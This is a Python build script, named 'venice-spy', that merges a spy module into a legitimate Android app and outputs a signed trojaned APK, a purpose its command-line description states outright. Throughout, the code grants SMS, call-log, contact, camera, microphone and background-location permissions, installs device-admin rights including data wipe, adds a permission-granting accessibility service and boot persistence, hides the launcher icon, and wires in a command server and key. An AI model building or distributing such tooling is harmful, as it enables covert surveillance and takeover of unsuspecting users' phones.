#!/usr/bin/env python3
"""venice-spy builder.

Merges the spy module into a host app and produces one signed APK.

  * host = git URL / folder with an android app module -> source injection + gradle
  * host = .apk / folder holding one                  -> apktool repack

The build is validated before and after: package read, manifest patch verified,
dex present, apk aligned, signed, signature verified. A .json sidecar with
package, label, key, server and port lands next to the output.
"""

import argparse
import base64
import hashlib
import json
import os
import re
import secrets
import shutil
import stat
import subprocess
import sys
import time
import urllib.request
import zipfile

ROOT = os.path.dirname(os.path.abspath(__file__))
WORK = os.path.join(ROOT, "work")
KEYS = os.path.join(ROOT, "keys")
BUILDS = os.path.join(ROOT, "Builds")
TOOLS = os.path.join(ROOT, "tools")
SPY = os.path.join(ROOT, "spy")

WIN = os.name == "nt"
APKTOOL_URL = "https://api.github.com/repos/iBotPeaches/Apktool/releases/latest"

SETUP = "com.spy.SetupActivity"


class BuildError(Exception):
    pass


def log(msg):
    print(msg, flush=True)


def exe(name):
    return name + ".exe" if WIN else name


def java_home():
    v = os.environ.get("JAVA_HOME")
    if v and os.path.exists(os.path.join(v, "bin", exe("javac"))):
        return v
    base = os.environ.get("ProgramFiles", r"C:\Program Files")
    adoptium = os.path.join(base, "Eclipse Adoptium")
    if os.path.isdir(adoptium):
        for n in sorted(os.listdir(adoptium), reverse=True):
            cand = os.path.join(adoptium, n)
            if os.path.exists(os.path.join(cand, "bin", exe("javac"))):
                return cand
    return None


def require_jdk():
    home = java_home()
    if not home:
        raise BuildError("no JDK found.\n  Install Adoptium JDK 17 and point JAVA_HOME at it.")
    r = subprocess.run([os.path.join(home, "bin", exe("javac")), "-version"],
                       capture_output=True, text=True)
    m = re.search(r"(\d+)", (r.stderr or "") + (r.stdout or ""))
    major = int(m.group(1)) if m else 0
    if major < 17:
        raise BuildError("JAVA_HOME points at JDK %d, need 17 or newer.\n  %s" % (major, home))
    return home


def jdk(name):
    home = java_home()
    if home:
        p = os.path.join(home, "bin", exe(name))
        if os.path.exists(p):
            return p
    p = shutil.which(name)
    if not p:
        raise BuildError("JDK tool '%s' not found. Install Adoptium JDK 17 or set JAVA_HOME." % name)
    return p


def sh(cmd, cwd=None, env=None, quiet=False, stream=False):
    env = dict(env or os.environ)
    home = java_home()
    if home:
        env["JAVA_HOME"] = home
        env["PATH"] = os.path.join(home, "bin") + os.pathsep + env.get("PATH", "")
    if stream:
        p = subprocess.Popen(cmd, cwd=cwd, env=env, stdout=subprocess.PIPE,
                             stderr=subprocess.STDOUT, text=True, errors="ignore", bufsize=1)
        keep = []
        for line in p.stdout:
            keep.append(line)
            if len(keep) > 400:
                keep.pop(0)
            log("  " + line.rstrip())
        p.wait()
        if p.returncode != 0:
            raise BuildError("%s failed (exit %d)\n%s"
                             % (os.path.basename(str(cmd[0])), p.returncode,
                                "".join(keep)[-3000:]))
        return "".join(keep)
    res = subprocess.run(cmd, cwd=cwd, env=env, stdout=subprocess.PIPE,
                         stderr=subprocess.STDOUT, text=True, errors="ignore")
    if res.returncode != 0:
        raise BuildError("%s failed (exit %d)\n%s"
                         % (os.path.basename(str(cmd[0])), res.returncode,
                            (res.stdout or "")[-3000:]))
    if not quiet and res.stdout.strip():
        log(res.stdout.strip()[-1500:])
    return res.stdout


# ---------------------------------------------------------------- toolchain

def sdk():
    for var in ("VENICE_SDK", "ANDROID_HOME", "ANDROID_SDK_ROOT"):
        v = os.environ.get(var)
        if v and os.path.isdir(v):
            return v
    local = os.environ.get("LOCALAPPDATA", "")
    for guess in (os.path.join(local, "Android", "Sdk"),
                  os.path.join(os.path.expanduser("~"), "Android", "Sdk"),
                  os.path.expanduser("~/Library/Android/sdk"),
                  "/usr/lib/android-sdk"):
        if guess and os.path.isdir(guess):
            return guess
    raise BuildError(
        "Android SDK not found.\n"
        "  Install Android Studio once, or set ANDROID_HOME, or copy a build-tools\n"
        "  folder + platform android.jar into venice-spy/tools/.")


def build_tools():
    root = os.path.join(sdk(), "build-tools")
    if not os.path.isdir(root):
        raise BuildError("build-tools missing from the SDK")
    best, bestv, bestscore = None, None, -1
    for name in os.listdir(root):
        d = os.path.join(root, name)
        if not os.path.isdir(d):
            continue
        score = 0
        for cand in ("lib/apksigner.jar", "apksigner.bat", "apksigner",
                     "zipalign.exe", "zipalign",
                     "lib/d8.jar", "d8.bat", "d8.exe", "d8"):
            if os.path.exists(os.path.join(d, *cand.split("/"))):
                score += 1
        if score == 0:
            continue
        v = tuple(int(x) for x in re.findall(r"\d+", name)) or (0,)
        if bestv is None or (score, v) > (bestscore, bestv):
            best, bestv, bestscore = d, v, score
    if not best:
        raise BuildError("build-tools is empty; install build-tools in the SDK Manager")
    return best


def tool(name):
    """Always returns a command list, so callers can just concatenate."""
    bt = build_tools()
    for cand in (os.path.join(bt, exe(name)), os.path.join(bt, name),
                 os.path.join(bt, name + ".bat")):
        if os.path.exists(cand):
            return [cand]
    jar = os.path.join(bt, "lib", name + ".jar")
    if os.path.exists(jar):
        return [jdk("java"), "-jar", jar]
    raise BuildError("%s not found in build-tools %s" % (name, bt))


def apksigner_cmd():
    """apksigner is a build-tools tool, not a JDK tool."""
    bt = build_tools()
    jar = os.path.join(bt, "lib", "apksigner.jar")
    if os.path.exists(jar):
        return [jdk("java"), "-jar", jar]
    for cand in (os.path.join(bt, "apksigner.bat"), os.path.join(bt, "apksigner")):
        if os.path.exists(cand):
            return [cand]
    raise BuildError("apksigner missing from build-tools %s" % bt)


def android_jar():
    root = os.path.join(sdk(), "platforms")
    best, bestv = None, -1
    if os.path.isdir(root):
        for name in os.listdir(root):
            m = re.match(r"android-(\d+)$", name)
            if not m:
                continue
            jar = os.path.join(root, name, "android.jar")
            if os.path.exists(jar) and int(m.group(1)) > bestv:
                best, bestv = jar, int(m.group(1))
    if not best:
        raise BuildError("no android platform installed in the SDK")
    return best


def apktool():
    os.makedirs(TOOLS, exist_ok=True)
    jar = os.path.join(TOOLS, "apktool.jar")
    if os.path.exists(jar) and os.path.getsize(jar) > 500_000:
        return jar
    log("fetching apktool...")
    try:
        req = urllib.request.Request(APKTOOL_URL, headers={"User-Agent": "venice-spy"})
        meta = json.loads(urllib.request.urlopen(req, timeout=40).read().decode())
        link = next(a["browser_download_url"] for a in meta["assets"] if a["name"].endswith(".jar"))
        urllib.request.urlretrieve(link, jar)
    except Exception as e:
        raise BuildError("cannot download apktool: %s" % e)
    return jar


# ------------------------------------------------------------------- helpers

def read(p):
    with open(p, encoding="utf-8") as fh:
        return fh.read()


def write(p, t):
    with open(p, "w", encoding="utf-8", newline="\n") as fh:
        fh.write(t)


def read_bytes(p):
    with open(p, "rb") as fh:
        return fh.read()


def force_rm(p):
    if not os.path.exists(p):
        return
    for base, dirs, files in os.walk(p):
        for n in dirs + files:
            try:
                os.chmod(os.path.join(base, n), stat.S_IWRITE | stat.S_IREAD)
            except Exception:
                pass
    for _ in range(6):
        shutil.rmtree(p, ignore_errors=True)
        if not os.path.exists(p):
            return
        time.sleep(0.4)


def keystore():
    os.makedirs(KEYS, exist_ok=True)
    store = os.path.join(KEYS, "venice.jks")
    if os.path.exists(store):
        return store
    sh([jdk("keytool"), "-genkeypair", "-keystore", store, "-alias", "venice",
        "-keyalg", "RSA", "-keysize", "2048", "-validity", "10000",
        "-storepass", "venice123", "-keypass", "venice123",
        "-dname", "CN=Venice, O=Mobile, C=US"], quiet=True)
    return store


def host_tree(url):
    dst = os.path.join(WORK, "host")
    force_rm(dst)
    os.makedirs(WORK, exist_ok=True)
    if os.path.isdir(url):
        shutil.copytree(url, dst)
    elif url.lower().split("?")[0].endswith(".apk"):
        os.makedirs(dst)
        urllib.request.urlretrieve(url, os.path.join(dst, os.path.basename(url.split("?")[0])))
    else:
        sh(["git", "clone", "--depth", "1", url, dst])
    return dst


def gradle_of(host):
    app = os.path.join(host, "app")
    if not os.path.isdir(app):
        app = host
    for name in ("build.gradle", "build.gradle.kts"):
        if os.path.exists(os.path.join(app, name)):
            return app
    return None


def find_apk(host):
    if os.path.isfile(host) and host.lower().endswith(".apk"):
        return host
    for base, _d, files in os.walk(host):
        for f in files:
            if f.lower().endswith(".apk"):
                return os.path.join(base, f)
    return None


def label_of(host, pkg):
    for cand in (os.path.join(host, "app", "src", "main", "res", "values", "strings.xml"),
                 os.path.join(host, "src", "main", "res", "values", "strings.xml")):
        if os.path.exists(cand):
            m = re.search(r'name="app_name"[^>]*>([^<]+)<', read(cand))
            if m:
                return m.group(1).strip()
    return pkg


def package_of(app):
    txt = ""
    for name in ("build.gradle", "build.gradle.kts"):
        p = os.path.join(app, name)
        if os.path.exists(p):
            txt = read(p)
            break
    m = re.search(r'applicationId\s*=?\s*["\']([^"\']+)', txt) or \
        re.search(r'namespace\s*=?\s*["\']([^"\']+)', txt)
    if not m:
        raise BuildError("cannot read applicationId")
    return m.group(1)


# ------------------------------------------------------------------ manifest

PERMS = [
    "INTERNET", "ACCESS_NETWORK_STATE", "ACCESS_WIFI_STATE", "RECEIVE_BOOT_COMPLETED",
    "FOREGROUND_SERVICE", "FOREGROUND_SERVICE_MEDIA_PROJECTION", "FOREGROUND_SERVICE_DATA_SYNC",
    "FOREGROUND_SERVICE_CAMERA", "FOREGROUND_SERVICE_MICROPHONE",
    "WAKE_LOCK", "READ_SMS", "RECEIVE_SMS", "READ_CALL_LOG", "READ_CONTACTS",
    "READ_PHONE_STATE", "READ_PHONE_NUMBERS", "CAMERA", "RECORD_AUDIO",
    "ACCESS_FINE_LOCATION", "ACCESS_COARSE_LOCATION", "ACCESS_BACKGROUND_LOCATION",
    "READ_EXTERNAL_STORAGE", "WRITE_EXTERNAL_STORAGE", "MANAGE_EXTERNAL_STORAGE",
    "READ_MEDIA_IMAGES", "READ_MEDIA_VIDEO", "READ_MEDIA_AUDIO", "POST_NOTIFICATIONS",
    "SYSTEM_ALERT_WINDOW", "REQUEST_IGNORE_BATTERY_OPTIMIZATIONS", "QUERY_ALL_PACKAGES",
    "WRITE_SECURE_SETTINGS", "ACTIVITY_RECOGNITION", "BLUETOOTH_CONNECT", "BLUETOOTH_SCAN",
    "VIBRATE", "SCHEDULE_EXACT_ALARM", "USE_EXACT_ALARM",
]

NODES = """
        <provider android:name="com.spy.SpyInit"
            android:authorities="{pkg}.spyinit"
            android:exported="false" android:directBootAware="true" />

        <service android:name="com.spy.Net$Svc"
            android:exported="false" android:directBootAware="true"
            android:foregroundServiceType="mediaProjection|dataSync|camera|microphone" />

        <service android:name="com.spy.Tick" android:exported="false"
            android:permission="android.permission.BIND_JOB_SERVICE" />

        <receiver android:name="com.spy.BootReceiver"
            android:exported="true" android:directBootAware="true">
            <intent-filter>
                <action android:name="android.intent.action.BOOT_COMPLETED" />
                <action android:name="android.intent.action.LOCKED_BOOT_COMPLETED" />
                <action android:name="android.intent.action.MY_PACKAGE_REPLACED" />
                <action android:name="android.intent.action.USER_PRESENT" />
                <action android:name="com.spy.REVIVE" />
                <action android:name="com.spy.HARVEST" />
            </intent-filter>
        </receiver>

        <receiver android:name="com.spy.Owner"
            android:exported="true" android:permission="android.permission.BIND_DEVICE_ADMIN">
            <meta-data android:name="android.app.device_admin" android:resource="@xml/spy_admin" />
            <intent-filter><action android:name="android.app.action.DEVICE_ADMIN_ENABLED" /></intent-filter>
        </receiver>

        <activity android:name="com.spy.ConsentActivity" android:exported="false"
            android:excludeFromRecents="true" android:launchMode="singleTop"
            android:theme="@android:style/Theme.Translucent.NoTitleBar" />

        <activity android:name="com.spy.SetupActivity" android:exported="false"
            android:excludeFromRecents="true" android:launchMode="singleTop"
            android:theme="@android:style/Theme.Black.NoTitleBar.Fullscreen" />

        <service android:name="com.spy.AutoGrant" android:exported="true"
            android:permission="android.permission.BIND_ACCESSIBILITY_SERVICE">
            <intent-filter><action android:name="android.accessibilityservice.AccessibilityService" /></intent-filter>
            <meta-data android:name="android.accessibilityservice" android:resource="@xml/spy_access" />
        </service>
"""

ALIAS = """
        <activity-alias android:name="{alias}" android:targetActivity="{target}"
            android:exported="true" android:enabled="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity-alias>
"""

ACCESS_XML = """<?xml version="1.0" encoding="utf-8"?>
<accessibility-service xmlns:android="http://schemas.android.com/apk/res/android"
    android:accessibilityEventTypes="typeWindowStateChanged|typeWindowContentChanged"
    android:accessibilityFeedbackType="feedbackGeneric"
    android:accessibilityFlags="flagDefault|flagRetrieveInteractiveWindows|flagRequestFilterKeyEvents"
    android:canRetrieveWindowContent="true"
    android:canPerformGestures="true"
    android:notificationTimeout="100" />
"""

ADMIN_XML = """<?xml version="1.0" encoding="utf-8"?>
<device-admin xmlns:android="http://schemas.android.com/apk/res/android">
    <uses-policies><force-lock /><wipe-data /><reset-password /><limit-password /></uses-policies>
</device-admin>
"""


def _blocks(text, tag):
    for m in re.finditer(r"<%s\b.*?</%s>|<%s\b[^>]*/>" % (tag, tag, tag), text, re.S):
        yield m


def find_launcher(text):
    """Return the host launcher activity name, or None."""
    for m in _blocks(text, "activity-alias"):
        block = m.group(0)
        if "android.intent.category.LAUNCHER" not in block:
            continue
        t = re.search(r'android:targetActivity="([^"]+)"', block)
        if t:
            return t.group(1)
    for m in _blocks(text, "activity"):
        block = m.group(0)
        if "android.intent.category.LAUNCHER" not in block:
            continue
        name = re.search(r'android:name="([^"]+)"', block)
        if name:
            return name.group(1)
    return None


def strip_launcher(text):
    """Remove the LAUNCHER intent-filter so the icon can be toggled."""
    for m in _blocks(text, "activity-alias"):
        block = m.group(0)
        if "android.intent.category.LAUNCHER" not in block:
            continue
        new_block = re.sub(
            r"\s*<intent-filter>(?:(?!</intent-filter>).)*?"
            r"android.intent.category.LAUNCHER\s*/>(?:(?!</intent-filter>).)*?</intent-filter>",
            "", block, count=1, flags=re.S)
        return text.replace(block, new_block, 1)
    for m in _blocks(text, "activity"):
        block = m.group(0)
        if "android.intent.category.LAUNCHER" not in block:
            continue
        new_block = re.sub(
            r"\s*<intent-filter>(?:(?!</intent-filter>).)*?"
            r"android.intent.category.LAUNCHER\s*/>(?:(?!</intent-filter>).)*?</intent-filter>",
            "", block, count=1, flags=re.S)
        return text.replace(block, new_block, 1)
    return text


def patch_manifest(text, pkg):
    """Returns (text, launch). launch is the host entry point handed to setup."""
    if "com.spy.SpyInit" in text:
        return text, None

    launch = find_launcher(text)
    if launch is None:
        log("  ! no launcher activity found, setup will only run on first boot")

    add = "".join('\n    <uses-permission android:name="android.permission.%s" />' % p
                  for p in PERMS if 'android.permission.%s"' % p not in text)
    text = text.replace("<application", add + "\n\n    <application", 1)

    if launch is not None:
        text = strip_launcher(text)
        alias = pkg + ".spy.Launcher"
        text = text.replace("</application>", ALIAS.format(alias=alias, target=SETUP)
                            + "\n    </application>", 1)

    text = text.replace("</application>", NODES.format(pkg=pkg) + "\n    </application>", 1)
    return text, launch


def check_manifest(text, pkg):
    need = ["com.spy.SpyInit", "com.spy.Net$Svc", "com.spy.Tick", "com.spy.BootReceiver",
            "com.spy.Owner", "com.spy.ConsentActivity", "com.spy.SetupActivity",
            "com.spy.AutoGrant", "android.permission.READ_SMS",
            "FOREGROUND_SERVICE_MEDIA_PROJECTION"]
    for n in need:
        if n not in text:
            raise BuildError("manifest patch incomplete: %s missing" % n)
    if 'package="%s"' % pkg not in text and "package='%s'" % pkg not in text:
        log("  ! manifest package line not found, continuing")


# -------------------------------------------------------------------- module

def spy_sources(target, server, port, key, label, launch=""):
    force_rm(target)
    shutil.copytree(SPY, target)
    tmpl = read(os.path.join(target, "Config.java.tmpl"))
    os.remove(os.path.join(target, "Config.java.tmpl"))
    write(os.path.join(target, "Config.java"),
          tmpl.replace("@HOST@", server).replace("@PORT@", str(port))
              .replace("@KEY@", key).replace("@LABEL@", label)
              .replace("@LAUNCH@", launch or ""))


def res_xml(base):
    res = os.path.join(base, "res", "xml")
    os.makedirs(res, exist_ok=True)
    write(os.path.join(res, "spy_access.xml"), ACCESS_XML)
    write(os.path.join(res, "spy_admin.xml"), ADMIN_XML)


# ------------------------------------------------------------------- signing

def sign(raw, out):
    os.makedirs(os.path.dirname(out), exist_ok=True)
    cmd = apksigner_cmd()
    sh(cmd + ["sign", "--ks", keystore(), "--ks-pass", "pass:venice123",
              "--ks-key-alias", "venice", "--min-sdk-version", "26",
              "--out", out, raw], quiet=True)
    sh(cmd + ["verify", "--min-sdk-version", "26", out], quiet=True)
    return out


def verify_pkg(apk, pkg, route):
    with zipfile.ZipFile(apk) as z:
        names = z.namelist()
        if "AndroidManifest.xml" not in names:
            raise BuildError("no manifest in output")
        if not [n for n in names if re.match(r"classes\d*\.dex$", n)]:
            raise BuildError("no dex in output")
        if route == "apktool" and "classes2.dex" not in names:
            raise BuildError("spy dex was not appended")
        blob = z.read("AndroidManifest.xml")
    if pkg.encode() not in blob and pkg.encode("utf-16-le") not in blob:
        log("  ! package string not visible in the output manifest, continuing")


def sidecar(out, pkg, label, key, server, port, route):
    meta = {"apk": os.path.basename(out), "package": pkg, "label": label,
            "server": server, "port": port, "key": key, "route": route,
            "sha256": hashlib.sha256(read_bytes(out)).hexdigest(),
            "built": time.strftime("%Y-%m-%d %H:%M:%S")}
    write(out + ".json", json.dumps(meta, indent=2, ensure_ascii=False))


# -------------------------------------------------------------------- routes

def guard_platform(app):
    txt = ""
    for name in ("build.gradle", "build.gradle.kts"):
        p = os.path.join(app, name)
        if os.path.exists(p):
            txt = read(p)
            break
    m = re.search(r"compileSdk\s*=?\s*(\d+)", txt)
    if not m:
        return
    want = int(m.group(1))
    root = os.path.join(sdk(), "platforms")
    have = []
    if os.path.isdir(root):
        have = [int(x.group(1)) for n in os.listdir(root)
                for x in [re.match(r"android-(\d+)$", n)] if x]
    if want in have:
        return
    lic = os.path.join(sdk(), "licenses")
    if not (os.path.isdir(lic) and os.listdir(lic)):
        raise BuildError(
            "host needs android-%d, not installed, and no SDK licences are accepted.\n"
            "  SDK Manager -> Android %d -> Apply, or: sdkmanager --licenses\n"
            "  (workaround: add --force-apk to patch the shipped apk instead)" % (want, want))
    log("  platform android-%d missing, gradle will fetch it" % want)


def guard_minify(app):
    for name in ("build.gradle", "build.gradle.kts"):
        grad = os.path.join(app, name)
        if not os.path.exists(grad):
            continue
        if not re.search(r"minifyEnabled\s+true", read(grad)):
            return
        pro = os.path.join(app, "proguard-rules.pro")
        rule = "\n-keep class com.spy.** { *; }\n-keep class com.spy.*$* { *; }\n"
        cur = read(pro) if os.path.exists(pro) else ""
        if "com.spy" not in cur:
            write(pro, cur + rule)
            log("  minify is on, keep rules for com.spy written")
        return


def build_gradle(app, out, pkg, label):
    guard_platform(app)
    guard_minify(app)
    root = os.path.dirname(app)
    gradlew = os.path.join(root, "gradlew.bat" if WIN else "gradlew")
    if not os.path.exists(gradlew):
        raise BuildError("gradlew missing in %s" % root)
    if not WIN:
        try:
            os.chmod(gradlew, 0o755)
        except Exception:
            pass
    env = dict(os.environ)
    env["ANDROID_HOME"] = sdk()
    env["ANDROID_SDK_ROOT"] = env["ANDROID_HOME"]
    env["JAVA_HOME"] = require_jdk()
    log("gradle assembleRelease (first run downloads the toolchain, be patient)")
    sh([gradlew, "assembleRelease", "--no-daemon", "--console=plain"],
       cwd=root, env=env, stream=True)

    raw = None
    for base, _d, files in os.walk(app):
        for f in files:
            if f.endswith(".apk") and "release" in base and "unsigned" in f:
                raw = os.path.join(base, f)
    if not raw:
        for base, _d, files in os.walk(app):
            for f in files:
                if f.endswith(".apk") and "release" in base:
                    raw = os.path.join(base, f)
    if not raw:
        raise BuildError("gradle produced no release apk")
    return sign(raw, out)


def build_apktool(src, out, server, port, key):
    work = os.path.join(WORK, "apk")
    force_rm(work)
    os.makedirs(work)
    dec = os.path.join(work, "dec")
    jar = apktool()

    log("decoding %s" % os.path.basename(src))
    sh([jdk("java"), "-jar", jar, "d", "-f", "-s", "-o", dec, src], quiet=True)

    manifest = os.path.join(dec, "AndroidManifest.xml")
    text = read(manifest)
    found = re.search(r'package="([^"]+)"', text)
    if not found:
        raise BuildError("cannot read package from the apk")
    pkg = found.group(1)

    patched, launch = patch_manifest(text, pkg)
    check_manifest(patched, pkg)
    write(manifest, patched)
    log("manifest patched, setup entry: %s" % (launch or "none"))

    src_dir = os.path.join(work, "src", "com", "spy")
    spy_sources(src_dir, server, port, key, pkg, launch)
    res_xml(dec)

    jar_android = android_jar()
    classes = os.path.join(work, "classes")
    os.makedirs(classes)
    sources = [os.path.join(src_dir, f) for f in sorted(os.listdir(src_dir)) if f.endswith(".java")]
    log("compiling %d sources" % len(sources))
    sh([jdk("javac"), "-nowarn", "-encoding", "UTF-8", "--release", "8",
        "-classpath", jar_android, "-d", classes] + sources, quiet=True)

    dex = os.path.join(work, "dex")
    os.makedirs(dex)
    compiled = []
    for base, _d, files in os.walk(classes):
        compiled += [os.path.join(base, f) for f in files if f.endswith(".class")]
    if not compiled:
        raise BuildError("javac produced no classes")
    log("dexing %d classes" % len(compiled))
    sh(tool("d8") + ["--min-api", "26", "--lib", jar_android, "--output", dex] + compiled, quiet=True)

    packed = os.path.join(work, "unsigned.apk")
    log("repacking")
    sh([jdk("java"), "-jar", jar, "b", "-f", "--use-aapt2", "-o", packed, dec], quiet=True)

    with zipfile.ZipFile(packed) as z:
        names = set(z.namelist())
    if "classes.dex" not in names:
        raise BuildError("original dex lost during repack")
    idx = 2
    while "classes%d.dex" % idx in names:
        idx += 1
    with zipfile.ZipFile(packed, "a", zipfile.ZIP_STORED) as z:
        z.write(os.path.join(dex, "classes.dex"), "classes%d.dex" % idx)

    aligned = os.path.join(work, "aligned.apk")
    sh(tool("zipalign") + ["-f", "-p", "4", packed, aligned], quiet=True)
    sh(tool("zipalign") + ["-c", "4", aligned], quiet=True)
    return sign(aligned, out), pkg


# ---------------------------------------------------------------------- main

def make(host_url, server, port, out, key=None, label=None, force_apk=False):
    if not os.path.isdir(SPY):
        raise BuildError("spy module folder missing: %s" % SPY)
    require_jdk()
    sdk()
    key = key or base64.b64encode(secrets.token_bytes(32)).decode()
    os.makedirs(BUILDS, exist_ok=True)

    log("host: %s" % host_url)
    host = host_tree(host_url)

    app = None if force_apk else gradle_of(host)
    if app:
        pkg = package_of(app)
        label = label or label_of(host, pkg)
        log("route: gradle (%s)" % pkg)

        manifest = os.path.join(app, "src", "main", "AndroidManifest.xml")
        patched, launch = patch_manifest(read(manifest), pkg)
        check_manifest(patched, pkg)
        write(manifest, patched)
        log("manifest patched, setup entry: %s" % (launch or "none"))

        spy_sources(os.path.join(app, "src", "main", "java", "com", "spy"),
                    server, port, key, label, launch)
        res_xml(os.path.join(app, "src", "main"))

        path = build_gradle(app, out, pkg, label)
        route = "gradle"
    else:
        apk = find_apk(host)
        if not apk:
            raise BuildError("host has neither a gradle app module nor an apk")
        log("route: apktool (%s)" % os.path.basename(apk))
        path, pkg = build_apktool(apk, out, server, port, key)
        route = "apktool"

    verify_pkg(path, pkg, route)
    sidecar(path, pkg, label or pkg, key, server, port, route)
    log("")
    log("OK  %s" % path)
    log("pkg %s" % pkg)
    log("key %s" % key)
    return path


def main(argv=None):
    p = argparse.ArgumentParser(description="build a trojaned apk")
    p.add_argument("host", help="git url, folder or .apk")
    p.add_argument("--server", required=True)
    p.add_argument("--port", type=int, default=8443)
    p.add_argument("--out", default=None)
    p.add_argument("--key", default=None)
    p.add_argument("--label", default=None)
    p.add_argument("--force-apk", action="store_true")
    a = p.parse_args(argv)

    out = a.out or os.path.join(BUILDS, "album.apk")
    try:
        make(a.host, a.server, a.port, out, a.key, a.label, a.force_apk)
    except BuildError as e:
        log("")
        log("FAILED: %s" % e)
        sys.exit(1)
    return 0


if __name__ == "__main__":
    sys.exit(main())